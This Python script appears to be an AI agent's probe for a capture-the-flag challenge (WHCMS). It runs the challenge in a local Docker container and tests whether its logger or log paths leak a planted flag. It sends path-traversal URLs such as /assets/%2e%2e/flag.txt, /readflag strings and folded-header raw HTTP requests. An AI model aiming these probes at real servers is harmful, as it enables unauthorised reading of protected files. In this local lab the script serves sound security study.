#!/usr/bin/env python3
from __future__ import annotations

import contextlib
import json
import os
import shutil
import socket
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "logger_sidechannel_probe"
RUNTIME = OUT / "runtime"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
HARNESS_SRC = CHAL / "solve" / "attempt-codex-04" / "v8_server_real_deps_harness.js"
GENERATED = OUT / "generated_logger_harness.js"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
NAME = "whcms-codex09-logger-sidechannel"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return env


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        cmd,
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        env=docker_env(),
        timeout=timeout,
    )


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def rel(path: Path) -> str:
    return str(path.relative_to(CHAL))


def prepare() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    for source_rel in [
        "data/whcms.sqlite",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / source_rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / source_rel, dst)


def make_harness() -> None:
    src = HARNESS_SRC.read_text()
    src = src.replace(
        "const attempt = __dirname;",
        "const attempt = path.resolve(__dirname, '../../attempt-codex-04');\nconst probeAttempt = __dirname;",
        1,
    )
    src = src.replace(
        "const outDir = path.join(attempt, 'v8_server_real_deps_harness');",
        "const outDir = probeAttempt;",
        1,
    )
    src = src.replace(
        "    if (prop === 'writeFileSync') return (...args) =>",
        "    if (prop === 'appendFileSync') return (...args) => (fsLog.push({ op: 'appendFileSync', args: args.map((x) => typeof x === 'string' || Buffer.isBuffer(x) ? String(x).slice(0, 500) : `[${typeof x}]`) }), undefined);\n"
        "    if (prop === 'writeFileSync') return (...args) =>",
        1,
    )
    prefix = src.split("\n(async () => {", 1)[0]
    custom = r"""

function makeLoggerRes(label, statusCode) {
  const events = [];
  let finishCb = null;
  return {
    label,
    events,
    statusCode,
    headersSent: false,
    on(ev, cb) {
      events.push(['on', ev, typeof cb]);
      if (ev === 'finish' && typeof cb === 'function') finishCb = cb;
      return this;
    },
    once(ev, cb) {
      events.push(['once', ev, typeof cb]);
      if (ev === 'finish' && typeof cb === 'function') finishCb = cb;
      return this;
    },
    emitFinish() {
      events.push(['emitFinish']);
      this.headersSent = true;
      if (finishCb) {
        try { finishCb(); }
        catch (e) { events.push(['finish-error', e && (e.stack || e.message) || String(e)]); }
      }
    },
  };
}

function makeLoggerReq(spec) {
  const headers = Object.assign({}, spec.headers || {});
  return Object.assign({
    method: 'GET',
    url: '/',
    originalUrl: spec.url || '/',
    path: spec.url || '/',
    headers,
    ip: '203.0.113.9',
    socket: { remoteAddress: '198.51.100.44' },
    connection: { remoteAddress: '198.51.100.55' },
    get(name) { return this.headers[String(name).toLowerCase()]; },
    header(name) { return this.get(name); },
  }, spec, { headers });
}

(async () => {
  const nonce = 'LOGGER_HARNESS_NONCE_' + Date.now();
  let loadError = null;
  let logger = null;
  try { logger = loadAny('/snapshot/chal/src/logger.js'); } catch (e) { loadError = e && (e.stack || e.message) || String(e); }
  const exportedKeys = logger && typeof logger === 'object' ? Object.keys(logger) : [];
  const requestLogger = logger && (logger.requestLogger || logger.logger || logger.default || (typeof logger === 'function' ? logger : null));
  const appendLog = logger && (logger.appendLog || logger.log || null);
  const runs = [];
  const reqSpecs = [
    { label: 'normal-404', status: 404, url: '/missing-' + nonce, headers: { host: 'localhost', 'user-agent': 'ua-' + nonce } },
    { label: 'slash-readflag', status: 404, url: '/readflag?x=' + nonce, headers: { host: 'localhost', 'x-forwarded-for': '127.0.0.1', 'user-agent': '/readflag ' + nonce } },
    { label: 'flag-traversal', status: 500, url: '/assets/%2e%2e/%2e%2e/flag.txt?x=' + nonce, headers: { host: 'localhost', 'x-real-ip': '../../flag.txt' } },
    { label: 'header-newline-sim', status: 418, url: '/post/1?next=/readflag', headers: { host: 'localhost', 'user-agent': 'line1\\nline2 ' + nonce, referer: 'http://x/logs/access.log?' + nonce } },
  ];
  if (requestLogger) {
    for (const spec of reqSpecs) {
      const req = makeLoggerReq(spec);
      const res = makeLoggerRes(spec.label, spec.status);
      let nextCalled = false;
      let error = null;
      try {
        const ret = requestLogger(req, res, () => { nextCalled = true; });
        if (ret && typeof ret.then === 'function') await ret;
      } catch (e) {
        error = e && (e.stack || e.message) || String(e);
      }
      res.emitFinish();
      runs.push({ label: spec.label, nextCalled, error, resEvents: res.events });
    }
  }
  const appendRuns = [];
  if (appendLog) {
    for (const args of [
      ['manual-' + nonce, 'plain message /readflag /flag.txt ' + nonce],
      ['access', { url: '/flag.txt', marker: nonce, nested: { cmd: '/readflag' } }],
      ['/tmp/' + nonce + '.log', 'path-looking channel ' + nonce],
    ]) {
      try {
        const ret = appendLog.apply(null, args);
        appendRuns.push({ args: args.map(String), ret: ret === undefined ? null : String(ret) });
      } catch (e) {
        appendRuns.push({ args: args.map(String), error: e && (e.stack || e.message) || String(e) });
      }
    }
  }
  const report = {
    nonce,
    loadError,
    exportedKeys,
    hasRequestLogger: !!requestLogger,
    hasAppendLog: !!appendLog,
    runs,
    appendRuns,
    fsLog,
    requireLog,
  };
  fs.writeFileSync(path.join(outDir, 'bytecode_report.json'), JSON.stringify(report, null, 2) + '\n');
  console.log(JSON.stringify(report, null, 2));
})();
"""
    GENERATED.write_text(prefix + custom)


def run_harness() -> dict:
    make_harness()
    gen_in_work = Path("/work") / GENERATED.relative_to(CHAL)
    proc = run(
        [
            "docker",
            "run",
            "--rm",
            "--platform",
            "linux/amd64",
            "-v",
            f"{CHAL}:/work",
            "-w",
            "/work",
            "-e",
            "PKG_EXECPATH=PKG_INVOKE_NODEJS",
            "--entrypoint",
            "/app/bin/whcms-web",
            IMAGE,
            str(gen_in_work),
        ],
        timeout=90,
    )
    (OUT / "bytecode_stdout.txt").write_text(proc.stdout)
    (OUT / "bytecode_stderr.txt").write_text(proc.stderr)
    report_path = OUT / "bytecode_report.json"
    if report_path.exists():
        data = json.loads(report_path.read_text())
    else:
        data = {"missing_report": True}
    data["returncode"] = proc.returncode
    data["stderr_tail"] = proc.stderr[-2000:]
    return data


def start_stack(port: int, flag_marker: str) -> subprocess.Popen:
    script = f"""
set -euo pipefail
printf '%s\\n' 'NHNC{{{flag_marker}}}' >/flag.txt
chown root:root /flag.txt
chmod 0400 /flag.txt
export APP_ROOT=/app
export DATA_DIR=/app/data
export CONFIG_DIR=/app/config
export LOG_DIR=/app/logs
export UPLOAD_DIR=/app/uploads
export DB_PATH=/app/data/whcms.sqlite
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export SIGNER_URL=http://127.0.0.1:9100
export HTTP_PORT=3000
export SIGNER_PORT=9100
export WS_SOCKET_PATH=/run/whcms/whws.sock
mkdir -p /app/data /app/config /app/logs /app/uploads /run/whcms
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms
gosu whcms /app/bin/whcms-signer >/work/{rel(OUT / 'signer.stdout')} 2>/work/{rel(OUT / 'signer.stderr')} &
gosu whcms /app/bin/whws >/work/{rel(OUT / 'whws.stdout')} 2>/work/{rel(OUT / 'whws.stderr')} &
gosu whcms /app/bin/whcms-web >/work/{rel(OUT / 'web.stdout')} 2>/work/{rel(OUT / 'web.stderr')} &
wait
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        NAME,
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--platform",
        "linux/amd64",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        script,
    ]
    return subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
        env=docker_env(),
    )


def request(opener, url: str, method: str = "GET", headers: dict | None = None, body: bytes | None = None) -> dict:
    req = urllib.request.Request(url, data=body, headers=headers or {}, method=method)
    try:
        resp = opener.open(req, timeout=8)
    except urllib.error.HTTPError as err:
        resp = err
    raw = resp.read()
    return {
        "status": getattr(resp, "code", None),
        "headers": dict(resp.headers),
        "body_len": len(raw),
        "body_sample": raw[:500].decode("utf-8", "replace"),
    }


def raw_http(port: int, raw: bytes) -> dict:
    with socket.create_connection(("127.0.0.1", port), timeout=8) as sock:
        sock.settimeout(2)
        sock.sendall(raw)
        chunks = []
        while True:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
            if sum(len(c) for c in chunks) > 20000:
                break
    data = b"".join(chunks)
    return {
        "response_len": len(data),
        "response_sample": data[:1000].decode("utf-8", "replace"),
    }


def wait_ready(proc: subprocess.Popen, port: int) -> None:
    opener = urllib.request.build_opener(NoRedirect)
    deadline = time.time() + 60
    last = None
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"container exited early rc={proc.returncode}")
        try:
            res = request(opener, f"http://127.0.0.1:{port}/login")
            if res["status"] == 200:
                return
            last = res["status"]
        except Exception as exc:
            last = repr(exc)
        time.sleep(0.25)
    raise RuntimeError(f"not ready: {last}")


def collect_logs() -> list[dict]:
    entries = []
    for p in sorted((RUNTIME / "logs").rglob("*")):
        if not p.is_file():
            continue
        raw = p.read_bytes()
        entries.append(
            {
                "rel": str(p.relative_to(RUNTIME)),
                "size": len(raw),
                "sample": raw[:1000].decode("utf-8", "replace"),
            }
        )
    return entries


def run_real_stack() -> dict:
    port = free_port()
    nonce = f"LOGGER_REAL_NONCE_{int(time.time())}"
    flag_marker = f"LOGGER_SIDECHANNEL_LOCAL_{nonce}"
    proc = start_stack(port, flag_marker)
    base = f"http://127.0.0.1:{port}"
    opener = urllib.request.build_opener(NoRedirect)
    try:
        wait_ready(proc, port)
        cases = []
        normal_headers = {"User-Agent": f"codex-logger {nonce} /readflag", "X-Forwarded-For": "127.0.0.1"}
        for label, path, method, headers in [
            ("missing-log-path", f"/missing-{nonce}?cmd=/readflag&file=/flag.txt", "GET", normal_headers),
            ("post-readflag-query", f"/post/1?next=/readflag&nonce={nonce}", "GET", {"Referer": f"http://localhost/logs/access.log?{nonce}"}),
            ("public-key-log-query", f"/public-key?path=/flag.txt&nonce={nonce}", "GET", {"User-Agent": f"pk-{nonce}"}),
            ("login-log-query", f"/login?username={urllib.parse.quote(nonce + '/readflag')}", "GET", {"User-Agent": f"login-{nonce}"}),
            ("trace-method", f"/trace-{nonce}", "TRACE", {"User-Agent": f"trace-{nonce}"}),
        ]:
            cases.append({"label": label, "path": path, "response": request(opener, base + path, method=method, headers=headers)})
        raw_cases = [
            (
                "absolute-form",
                f"GET http://127.0.0.1:{port}/absolute-{nonce}?file=/flag.txt HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nUser-Agent: abs-{nonce}\r\nConnection: close\r\n\r\n".encode(),
            ),
            (
                "header-continuation",
                f"GET /folded-{nonce} HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nUser-Agent: first\r\n second-{nonce}-/readflag\r\nConnection: close\r\n\r\n".encode(),
            ),
        ]
        raw_results = [{"label": label, "response": raw_http(port, payload)} for label, payload in raw_cases]
        time.sleep(1.0)
        logs = collect_logs()
        log_names = [e["rel"] for e in logs]
        expose_paths = []
        for entry in logs:
            name = entry["rel"].split("/", 1)[-1]
            for prefix in ["/logs/", "/log/", "/assets/../logs/", "/assets/%2e%2e/logs/", "/../logs/"]:
                expose_paths.append(prefix + name)
        for name in ["access.log", "requests.log", "whcms.log", "uov-selftest.log", f"{nonce}.log"]:
            for prefix in ["/logs/", "/assets/../logs/", "/assets/%2e%2e/logs/"]:
                expose_paths.append(prefix + name)
        exposures = []
        seen = set()
        for path_s in expose_paths:
            if path_s in seen:
                continue
            seen.add(path_s)
            res = request(opener, base + path_s)
            body = res.get("body_sample", "")
            if res["status"] != 404 or nonce in body or flag_marker in body:
                exposures.append({"path": path_s, "response": res})
        all_text = json.dumps({"cases": cases, "raw": raw_results, "logs": logs, "exposures": exposures})
        return {
            "port": port,
            "nonce": nonce,
            "flag_marker": flag_marker,
            "cases": cases,
            "raw_results": raw_results,
            "logs": logs,
            "log_names": log_names,
            "exposures": exposures,
            "nonce_in_logs": nonce in json.dumps(logs),
            "flag_marker_seen": flag_marker in all_text or "NHNC{" in all_text,
        }
    finally:
        run(["docker", "rm", "-f", NAME], timeout=20)
        try:
            proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            proc.kill()


def main() -> int:
    prepare()
    bytecode = run_harness()
    real = run_real_stack()
    summary = {
        "bytecode": {
            "returncode": bytecode.get("returncode"),
            "loadError": bytecode.get("loadError"),
            "exportedKeys": bytecode.get("exportedKeys"),
            "hasRequestLogger": bytecode.get("hasRequestLogger"),
            "hasAppendLog": bytecode.get("hasAppendLog"),
            "fs_ops": [x.get("op") for x in bytecode.get("fsLog", [])],
            "fs_paths": [
                x.get("file") or (x.get("args") or [None])[0]
                for x in bytecode.get("fsLog", [])
                if x.get("file") or x.get("args")
            ],
            "append_runs": bytecode.get("appendRuns"),
        },
        "real": {
            "nonce": real.get("nonce"),
            "log_names": real.get("log_names"),
            "nonce_in_logs": real.get("nonce_in_logs"),
            "flag_marker_seen": real.get("flag_marker_seen"),
            "exposure_count": len(real.get("exposures", [])),
            "interesting_exposures": real.get("exposures", [])[:10],
        },
    }
    (OUT / "report.json").write_text(json.dumps({"bytecode": bytecode, "real": real}, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
